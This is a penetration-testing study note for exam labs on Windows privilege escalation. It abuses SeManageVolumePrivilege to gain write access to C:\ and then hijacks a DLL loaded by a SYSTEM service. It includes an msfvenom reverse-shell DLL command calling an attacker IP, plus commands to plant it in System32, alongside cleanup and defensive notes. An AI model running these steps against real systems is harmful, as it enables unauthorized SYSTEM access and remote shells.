# 💾 SeManageVolumePrivilege
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ WINPE_HUB]]

> [!TLDR]
> **WHEN:** `whoami /priv` shows `SeManageVolumePrivilege` (volume-maintenance right; sometimes handed to non-admins by backup/storage software).
>
> **FLOW:** CONFIRM PRIV → ABUSE PRIV TO GAIN FULL WRITE ON `C:\` → DROP A DLL A SYSTEM SERVICE LOADS → RESTART/TRIGGER → SYSTEM
>
> **PRIMARY CHECKS:** `whoami /priv`, `SeManageVolumeExploit.exe`, writable `C:\Windows` paths
>
> **GOAL:** Convert a seemingly minor volume-management privilege into **arbitrary write under `C:\`**, then turn that write into SYSTEM via DLL hijacking of a privileged service.

> [!NOTE]
> Not in the core CPTS *Windows Privileges* table but shows up on real boxes/HTB — worth recognising. It's a **two-stage** priv: the privilege gets you the write primitive, then you reuse your existing **[[💊 09_DLL_Hijacking]]** playbook to finish.

---

## 🎯 OBJECTIVE
`SeManageVolumePrivilege` lets you perform volume maintenance tasks. The public exploit abuses it to grant your user **full control over the `C:\` volume** (it manipulates the volume's security so you can write into normally-protected directories like `C:\Windows\System32`). Once you can write there, you plant a DLL that a SYSTEM-level service or scheduled binary loads.

---

# 🔎 01 — DISCOVERY
```cmd
whoami /priv | findstr /i "SeManageVolume"
```
> [!CHECK]
> - `SeManageVolumePrivilege` present.
> - After running the exploit: can you now write to `C:\Windows\System32`? (`echo x > C:\Windows\System32\test.txt`).
> - Identify a SYSTEM process with a **missing / hijackable DLL** (Procmon "NAME NOT FOUND" on a `.dll`).

---

# 🧭 02 — DECISION TREE
```text
         SeManageVolumePrivilege present
                     │
                     ▼
     Run SeManageVolumeExploit.exe  → full write on C:\
                     │
                     ▼
     Find a DLL a SYSTEM service loads from a now-writable path
     (classic target: tzres.dll / wptsextensions.dll for the
      Task Scheduler / Performance path, or a service's own dir)
                     │
                     ▼
     Drop malicious DLL → restart service / wait for trigger → SYSTEM
```

---

# 💥 03 — EXPLOITATION

### Stage 1 — gain the write primitive
```cmd
SeManageVolumeExploit.exe
:: on success your user gets write access across C:\ (incl. System32)
```
### Stage 2 — DLL hijack a SYSTEM context
```text
Pick a DLL loaded by a SYSTEM service/task from a writable location.
Common exam target: the Performance/WPT path →
  C:\Windows\System32\wbem\  or  a *.dll the task scheduler resolves
Build a matching malicious DLL (msfvenom dll / custom) and drop it in place.
```
```bash
# attacker: generate payload DLL
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.5 LPORT=443 -f dll -o evil.dll
```
```cmd
copy evil.dll C:\Windows\System32\<hijacked>.dll
:: trigger: restart the service, or reboot, or run the task
```
> [!TIP]
> Confirm the exact DLL + load path with **Procmon** (filter: Result = NAME NOT FOUND, Path ends with `.dll`) before dropping — don't guess. This is just your **[[💊 09_DLL_Hijacking]]** note applied to the new write primitive.

---

# 🧪 04 — VERIFICATION
```cmd
echo test > C:\Windows\System32\poc.txt   :: Stage 1 worked if this succeeds
whoami                                      :: Stage 2 → nt authority\system
```
> [!SUCCESS]
> Write to System32 succeeds, then the hijacked DLL runs your payload as SYSTEM.

---

# 🧹 05 — CLEANUP
```cmd
del C:\Windows\System32\poc.txt
del C:\Windows\System32\<hijacked>.dll
del C:\Temp\SeManageVolumeExploit.exe
```
> [!WARNING]
> You changed the `C:\` volume ACL — note it in the report; a defender should reset volume permissions. Remove the planted DLL so you don't leave a SYSTEM-exec backdoor.

---

# 🗺️ 06 — EXAM MENTAL MODEL
```text
SeManageVolume = "volume maintenance" → public exploit → FULL WRITE on C:\
Write on C:\  +  a hijackable SYSTEM DLL  = SYSTEM
It's a WRITE PRIMITIVE, not a shell — chain it into DLL hijacking.
```

---

# ⚡ 07 — QUICK REFERENCE
| Goal | Command |
| --- | --- |
| Confirm | `whoami /priv \| findstr /i SeManageVolume` |
| Get write | `SeManageVolumeExploit.exe` |
| Test write | `echo x > C:\Windows\System32\poc.txt` |
| Payload DLL | `msfvenom -p windows/x64/shell_reverse_tcp ... -f dll -o evil.dll` |
| Finish | drop DLL → restart service → [[💊 09_DLL_Hijacking]] |

---

# 🛡️ 08 — DEFENSIVE NOTES
| Attack Vector | Detection | Mitigation |
| --- | --- | --- |
| SeManageVolume → write C:\ | Volume ACL change; new/modified DLLs in System32 (FIM, Sysmon 11) | Don't grant SeManageVolume to non-admins; FIM on System32; WDAC/app allow-listing |

---

# 🧠 09 — MUST REMEMBER
> [!ABSTRACT]
> A "harmless" volume-maintenance privilege is a **disguised arbitrary-write**. The privilege gets you write on `C:\`; DLL hijacking turns that write into SYSTEM. Always ask of any odd privilege: *does it give me READ, WRITE, or EXECUTE as SYSTEM?* — then route to the matching note.

> [!TLDR]
> **1. `whoami /priv` SeManageVolume → 2. run exploit → full C:\ write → 3. hijack a SYSTEM-loaded DLL → 4. trigger → SYSTEM.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ WINPE_HUB]]  ·  Manual home → [[README]]

> [!NOTE] 🔗 Related
> [[🎖️ 03_Privileges]] · [[💊 09_DLL_Hijacking]] · [[🔓 08_Weak_Service_Permissions]]
